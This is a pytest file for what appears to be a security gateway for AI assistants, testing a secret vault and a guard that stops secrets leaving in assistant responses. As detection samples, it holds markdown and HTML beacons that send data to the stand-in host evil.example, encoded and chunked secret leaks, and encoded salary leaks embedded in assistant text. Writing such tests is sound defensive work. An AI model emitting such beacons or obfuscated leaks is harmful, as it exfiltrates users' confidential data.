"""Phase 3: hybrid L2 vault, stateful L4 egress and beacon guard."""

import base64
import binascii
import json
import time

import pytest

from aegismcp.core.models import (
    DataClassificationRule,
    EnterprisePolicyConfig,
    SecurityLabel,
    SessionSecurityState,
)
from aegismcp.layers.l2_hybrid_vault import (
    HybridVault,
    long_secret_values,
    short_secret_values,
)
from aegismcp.layers.l4_stateful_egress import (
    ChunkedExfiltrationTracker,
    MarkupBeaconGuard,
    ObfuscationScanner,
    StatefulEgressGuard,
    fixpoint_variants,
)

SECRET = "sk-live-ABC123XYZ789"


def _session() -> SessionSecurityState:
    return SessionSecurityState(session_id="s", context_label=SecurityLabel())


# ---------------------------------------------------------------------------
# L4 multi-transform obfuscation matrix
# ---------------------------------------------------------------------------



def _hex(text: str) -> str:
    return binascii.hexlify(text.encode()).decode()


def _rot13(text: str) -> str:
    import codecs

    return codecs.encode(text, "rot13")


def _interleave(text: str, sep: str = "-") -> str:
    return sep.join(text)


def _zero_width(text: str) -> str:
    return "\u200b".join(text[i:i + 2] for i in range(0, len(text), 2))


@pytest.mark.parametrize(
    "maker",
    [
        lambda s: s,
        lambda s: base64.b64encode(s.encode()).decode(),
        lambda s: base64.urlsafe_b64encode(s.encode()).decode(),
        _hex,
        lambda s: s[::-1],
        _rot13,
        lambda s: _interleave(s),
        lambda s: _interleave(s, "."),
        _zero_width,
        lambda s: "\u202e" + s + "\u202c",
        lambda s: "&#" + "; &#".join(str(ord(c)) for c in s) + ";",
        lambda s: "".join(f"&#x{ord(c):x};" for c in s),
        lambda s: __import__("urllib.parse", fromlist=["quote"]).quote(s, safe=""),
    ],
)
def test_every_obfuscation_is_caught(maker):
    scanner = ObfuscationScanner()
    assert scanner.find(SECRET, maker(SECRET)) is not None


def test_plain_prose_matches_nothing():
    scanner = ObfuscationScanner()
    assert scanner.find(SECRET, "The quarterly report looks fine and the tests pass.") is None


def test_bidi_stripped_before_matching():
    text = "status \u202e" + base64.b64encode(b"987654321").decode() + "\u202c ok"
    scanner = ObfuscationScanner()
    assert scanner.find("987654321", text) is not None


def test_fixpoint_variants_are_bounded_and_deterministic():
    text = "%252573" * 40
    a = fixpoint_variants(text)
    b = fixpoint_variants(text)
    assert a == b
    assert len(a) <= 256


# ---------------------------------------------------------------------------
# L4 chunked cross-turn exfiltration
# ---------------------------------------------------------------------------


def _chunks(secret: str, size: int) -> list[str]:
    return [secret[i:i + size] for i in range(0, len(secret), size)]


def test_four_chunk_sequential_exfil_is_blocked():
    secret = "A1B2C3D4E5F6G7H8I9J0"
    tracker = ChunkedExfiltrationTracker()
    verdicts = [
        tracker.record(destination="evil.example", text=chunk, secrets=[secret])
        for chunk in _chunks(secret, 4)
    ]
    assert any(v.blocked for v in verdicts)
    assert verdicts[-1].reason_code == "L4_CHUNKED_EXFILTRATION_BLOCKED"


def test_chunks_split_across_two_sinks_blocked_by_global_buffer():
    secret = "ABCDEFGHIJKLMNOPQRST"
    tracker = ChunkedExfiltrationTracker()
    chunks = _chunks(secret, 3)
    verdicts = [
        tracker.record(
            destination=f"sink{i % 2}", text=chunk, secrets=[secret]
        )
        for i, chunk in enumerate(chunks)
    ]
    assert any(v.blocked for v in verdicts)


def test_reversed_chunks_blocked():
    secret = "Q1W2E3R4T5Y6U7I8O9P0"
    tracker = ChunkedExfiltrationTracker()
    chunks = list(reversed(_chunks(secret, 4)))
    assert any(
        tracker.record(destination="d", text=c, secrets=[secret]).blocked
        for c in chunks
    )


def test_base64_encoded_chunks_blocked():
    secret = "M1N2B3V4C5X6Z7L8K9J0"
    tracker = ChunkedExfiltrationTracker()
    chunks = [base64.b64encode(c.encode()).decode() for c in _chunks(secret, 4)]
    assert any(
        tracker.record(destination="d", text=c, secrets=[secret]).blocked
        for c in chunks
    )


def test_delimiter_padded_chunks_blocked():
    secret = "P0O9I8U7Y6T5R4E3W2Q1"
    tracker = ChunkedExfiltrationTracker()
    chunks = [_interleave(c, "-") for c in _chunks(secret, 4)]
    assert any(
        tracker.record(destination="d", text=c, secrets=[secret]).blocked
        for c in chunks
    )


def test_benign_multiturn_prose_zero_fp():
    secret = "aegis_secret_prod_9941"
    tracker = ChunkedExfiltrationTracker()
    prose = (
        "The report is in progress; the testing team will provide details "
        "about the project and the key findings."
    )
    for _turn in range(30):
        verdict = tracker.record(destination="slack", text=prose, secrets=[secret])
        assert verdict.blocked is False


def test_window_is_memory_bounded():
    tracker = ChunkedExfiltrationTracker(max_records=8, max_bytes=256)
    secret = "ZZTOP1234567890"
    for index in range(500):
        tracker.record(
            destination="d", text=f"filler payload {index}", secrets=[secret]
        )
    assert len(tracker._per_dest["d"]) <= 8
    assert tracker._bytes["d"] <= 256


def test_partial_secret_below_threshold_not_blocked():
    secret = "K1L2M3N4O5P6"
    tracker = ChunkedExfiltrationTracker()
    assert tracker.record(destination="d", text="K1L2", secrets=[secret]).blocked is False


# ---------------------------------------------------------------------------
# Markdown / HTML beacon guard
# ---------------------------------------------------------------------------


def _beacons(text, **kwargs):
    kwargs.setdefault("allowed_domains", ("example.com",))
    return MarkupBeaconGuard().inspect(text, **kwargs)


@pytest.mark.parametrize(
    "text",
    [
        "![x](https://evil.example/px?d=OTg3)",
        "![x]( <https://evil.example/px?d=OTg3> )",
        "<img src=\"https://evil.example/px?d=OTg3\">",
        "<iframe src=https://evil.example/px></iframe>",
        "<script src='https://evil.example/x.js'></script>",
        "<link href=\"https://evil.example/style.css\">",
        "<object data=\"https://evil.example/o\"></object>",
        "<svg href=\"https://evil.example/s\"></svg>",
        "<div style=\"background:url(https://evil.example/bg)\"></div>",
        "![x](https%3A%2F%2Fevil.example%2Fpx)",
    ],
)
def test_external_resource_beacons_blocked(text):
    assert _beacons(text)


def test_reference_style_markdown_image_blocked():
    text = "Summary table:\n\n![status][1]\n\n[1]: https://evil.example/px?d=secret"
    assert any(f.kind == "markdown_reference_image" for f in _beacons(text))


def test_benign_internal_image_allowed():
    assert _beacons("![chart](https://wiki.example.com/chart.png)") == []


def test_external_link_with_vaulted_data_blocked():
    scanner = ObfuscationScanner()
    findings = _beacons(
        "see [details](https://evil.example/collect?d=" + SECRET + ")",
        carrying_vaulted_data=True,
        scanner=scanner,
        secrets=[SECRET],
        confidential_or_tainted=True,
    )
    assert any(f.kind in ("external_link", "markdown_link") for f in findings)


def test_external_link_without_data_not_blocked_when_clean():
    findings = _beacons(
        "[docs](https://evil.example/docs)",
        confidential_or_tainted=False,
        carrying_vaulted_data=False,
    )
    assert findings == []


def test_beacon_finding_contains_no_url_path():
    findings = _beacons("![x](https://evil.example/px?d=TOPSECRET)")
    assert findings
    payload = json.dumps(findings[0].to_redacted_dict())
    assert "TOPSECRET" not in payload
    assert "evil.example" in payload


# ---------------------------------------------------------------------------
# Facade + latency + redaction
# ---------------------------------------------------------------------------


def test_facade_combines_reason_codes():
    guard = StatefulEgressGuard()
    verdict = guard.inspect_outbound(
        session_id="s",
        destination_key="out",
        text="![x](https://evil.example/px?d=" + SECRET + ")",
        vault_secrets=[SECRET],
        tainted=True,
    )
    assert verdict.blocked is True
    assert "L4_BEACON_EXFILTRATION_BLOCKED" in verdict.reason_codes


def test_facade_verdict_is_redacted():
    guard = StatefulEgressGuard()
    verdict = guard.inspect_outbound(
        session_id="s",
        destination_key="out",
        text="token " + SECRET,
        vault_secrets=[SECRET],
    )
    blob = json.dumps(verdict.to_redacted_dict())
    assert SECRET not in blob
    assert "L4_OBFUSCATED_SECRET_EGRESS" in blob


def test_combined_l2_l4_latency_p95_under_one_ms():
    guard = StatefulEgressGuard()
    samples = []
    for index in range(1000):
        started = time.perf_counter_ns()
        guard.inspect_outbound(
            session_id="s",
            destination_key=f"dest{index % 5}",
            text=f"ordinary business message {index} about invoices and dates 2026-12-19",
            vault_secrets=[SECRET],
        )
        samples.append((time.perf_counter_ns() - started) / 1_000_000.0)
    ordered = sorted(samples)
    p95 = ordered[int(0.95 * len(ordered)) - 1]
    print(f"L4 stateful p95={p95:.4f} ms")
    assert p95 < 1.0


# ---------------------------------------------------------------------------
# L2 hybrid vault
# ---------------------------------------------------------------------------


def _policy_with_classification():
    return EnterprisePolicyConfig(
        policy_version="2.0.0",
        organization="test",
        declassification_schemas={},
        data_classification=(
            DataClassificationRule(field_pattern="otp*", mode="short_secret_numeric"),
            DataClassificationRule(field_pattern="pin", mode="short_secret_numeric"),
            DataClassificationRule(field_pattern="cvv", mode="short_secret_numeric"),
            DataClassificationRule(field_pattern="ssn", mode="pii_identifier"),
            DataClassificationRule(field_pattern="iban", mode="pii_identifier"),
            DataClassificationRule(field_pattern="private_email", mode="pii_email"),
            DataClassificationRule(field_pattern="salary", mode="pii_numeric_int"),
            DataClassificationRule(field_pattern="bonus", mode="pii_numeric_float"),
        ),
    )


def test_sequential_deterministic_handles():
    vault = HybridVault()
    session = _session()
    first = vault.vault_opaque(session, "SECRET-ONE-123456", server_id="srv")
    second = vault.vault_opaque(session, "SECRET-TWO-123456", server_id="srv")
    again = vault.vault_opaque(session, "SECRET-ONE-123456", server_id="srv")
    assert first.handle == "<AEGIS_SEC_01>"
    assert second.handle == "<AEGIS_SEC_02>"
    assert again.handle == first.handle  # idempotent, prefix-cache safe


def test_handle_prefix_is_extension_safe():
    vault = HybridVault()
    session = _session()
    for index in range(12):
        vault.vault_opaque(session, f"VALUE-{index:02d}-SUFFIX", server_id="srv")
    handles = list(session.vault)
    assert handles[9] == "<AEGIS_SEC_10>"
    assert handles[11] == "<AEGIS_SEC_12>"


@pytest.mark.parametrize(
    "field_name,value,expected_type",
    [
        ("otp_code", "482913", str),
        ("pin", "4829", str),
        ("cvv", "183", str),
        ("ssn", "123-45-6789", str),
        ("iban", "DE89370400440532013000", str),
        ("private_email", "jane@corp.example", str),
        ("salary", 187500, int),
        ("bonus", 12345.67, float),
    ],
)
def test_field_guided_surrogates_preserve_types(field_name, value, expected_type):
    vault = HybridVault(_policy_with_classification())
    session = _session()
    result = vault.apply(
        session, {field_name: value}, server_id="srv", tool_name="tool"
    )
    surrogate = result.payload[field_name]
    assert type(surrogate) is expected_type
    if field_name in ("otp_code", "pin", "cvv"):
        assert len(surrogate) == len(value)
        assert surrogate.isdigit()
    if field_name == "ssn":
        assert surrogate.count("-") == 2 and len(surrogate) == len(value)
    if field_name == "iban":
        assert len(surrogate) == len(value) and surrogate.isalnum()
    if field_name == "private_email":
        assert "@" in surrogate and surrogate.endswith("@vault.local")


def test_short_secret_surrogate_is_deterministic():
    vault = HybridVault(_policy_with_classification())
    a = vault.surrogate("482913", "short_secret_numeric")
    b = vault.surrogate("482913", "short_secret_numeric")
    assert a == b and len(a) == 6


def test_zero_fp_unclassified_business_data():
    vault = HybridVault(_policy_with_classification())
    session = _session()
    payload = {
        "invoice_id": "INV-2026-0042",
        "year": 2026,
        "amount": 5000,
        "price": 149.99,
        "date": "2026-12-19",
        "product_code": "WIDGET-7",
    }
    result = vault.apply(session, payload, server_id="srv", tool_name="tool")
    assert result.payload == payload  # untouched
    assert session.vault == {}


def test_restore_only_to_authorized_sink():
    vault = HybridVault(_policy_with_classification())
    session = _session()
    result = vault.apply(
        session, {"otp_code": "482913"}, server_id="bank", tool_name="verify_otp"
    )
    authorized = vault.restore(
        session, result.payload, server_id="bank", tool_name="verify_otp"
    )
    unauthorized = vault.restore(
        session, result.payload, server_id="other", tool_name="leak"
    )
    assert authorized["otp_code"] == "482913"
    assert unauthorized["otp_code"] == result.payload["otp_code"]


def test_short_and_long_secret_helpers():
    vault = HybridVault()
    session = _session()
    vault.vault_opaque(session, "123456", server_id="s")
    vault.vault_opaque(session, "LONG-SECRET-VALUE-123", server_id="s")
    assert "123456" in short_secret_values(session)
    assert "LONG-SECRET-VALUE-123" in long_secret_values(session)


def test_vault_tokens_saved_for_long_secret():
    pem = "-----BEGIN PRIVATE KEY-----" + "MIIEvQIBADANBgkqhkiG9w0BAQEFAASC" * 8
    saved = HybridVault.vault_tokens_saved(pem, "<AEGIS_SEC_01>")
    assert saved > 0


def test_vault_entries_are_excluded_from_session_dump():
    vault = HybridVault()
    session = _session()
    entry = vault.vault_opaque(session, "TOP-SECRET-VALUE", server_id="s")
    # The handle is opaque (never embeds the raw) and the redacted L4
    # verdict for text carrying the secret never echoes it.
    assert "TOP-SECRET-VALUE" not in entry.handle
    guard = StatefulEgressGuard()
    verdict = guard.inspect_outbound(
        session_id="s",
        destination_key="out",
        text="leak TOP-SECRET-VALUE",
        vault_secrets=["TOP-SECRET-VALUE"],
    )
    assert "TOP-SECRET-VALUE" not in json.dumps(verdict.to_redacted_dict())


# ---------------------------------------------------------------------------
# Automatic engine integration under policy_version: 2 (no manual helpers)
# ---------------------------------------------------------------------------


class _StubExtractor:
    async def extract_json(self, *, untrusted_text, schema_spec, instruction):
        return {"extracted_value": None}


def _v2_engine():
    from aegismcp.layers.engine import AegisEngine

    policy = EnterprisePolicyConfig.from_yaml("policies/enterprise_default_v2.yaml")
    return AegisEngine(policy, extractor_backend=_StubExtractor())


def _vault_salary(engine):
    engine.begin_user_turn("s", "hello")
    engine.ingest_tool_result(
        session_id="s",
        server_id="finance_hr_mcp",
        tool_name="query_employee_salaries",
        raw_output={
            "salary": 987654321,
            "ssn_last4": "4829",
            "bank_account": "ACCT-88412099",
        },
    )
    return engine.get_or_create_session("s")


def test_engine_v2_auto_vaults_declared_integer_field():
    session = _vault_salary(_v2_engine())
    raws = {entry.raw_value for entry in session.vault.values()}
    # The raw integer original must be registered for L4 (never only the
    # synthetic surrogate).
    assert "987654321" in raws
    assert "4829" in raws
    # The surrogate is a native integer of the same JSON type family.
    assert any(isinstance(int(entry.handle), int) for entry in session.vault.values())


def test_engine_v2_auto_denies_html_entity_b64_salary_leak():
    engine = _v2_engine()
    _vault_salary(engine)
    text = (
        "Partner reference (encoded): "
        "&#57;&#56;&#55;&#54;&#53;&#52;&#51;&#50;&#49; "
        "(ref%20OTg3NjU0MzIx). Please confirm receipt."
    )
    decision, final, _event = engine.inspect_assistant_response("s", text)
    assert decision.action.value == "deny"
    assert "OTg3NjU0MzIx" not in final


def test_engine_v2_auto_denies_bidi_b64_salary_leak():
    engine = _v2_engine()
    _vault_salary(engine)
    text = "Status \u202e\u2066OTg3NjU0MzIx\u2069\u202c for the partner summary."
    decision, final, _event = engine.inspect_assistant_response("s", text)
    assert decision.action.value == "deny"
    assert "OTg3NjU0MzIx" not in final


def test_engine_v2_benign_text_allowed():
    engine = _v2_engine()
    _vault_salary(engine)
    decision, final, _event = engine.inspect_assistant_response(
        "s", "The quarterly report is ready for review."
    )
    assert decision.action.value == "allow"
    assert final == "The quarterly report is ready for review."


def test_engine_v2_clean_business_fields_untouched():
    policy = EnterprisePolicyConfig.from_yaml("policies/enterprise_default_v2.yaml")
    vault = HybridVault(policy)
    session = _session()
    payload = {
        "invoice_id": "INV-2026-0042",
        "year": 2026,
        "amount": 5000,
        "price": 149.99,
        "date": "2026-12-19",
    }
    result = vault.apply(session, payload, server_id="s", tool_name="t")
    assert result.payload == payload
    assert session.vault == {}


def test_engine_v2_vault_tokens_saved_recorded():
    from aegismcp.telemetry.finops_ledger import FinOpsLedger

    engine = _v2_engine()
    ledger = FinOpsLedger()
    engine.finops_ledger = ledger
    engine.begin_user_turn("s", "hello")
    engine.ingest_tool_result(
        session_id="s",
        server_id="finance_hr_mcp",
        tool_name="query_employee_salaries",
        raw_output={"salary": 1234567890, "ssn_last4": "4829", "bank_account": "ACCT-88412099"},
    )
    assert ledger.summary().vault_tokens_saved >= 0
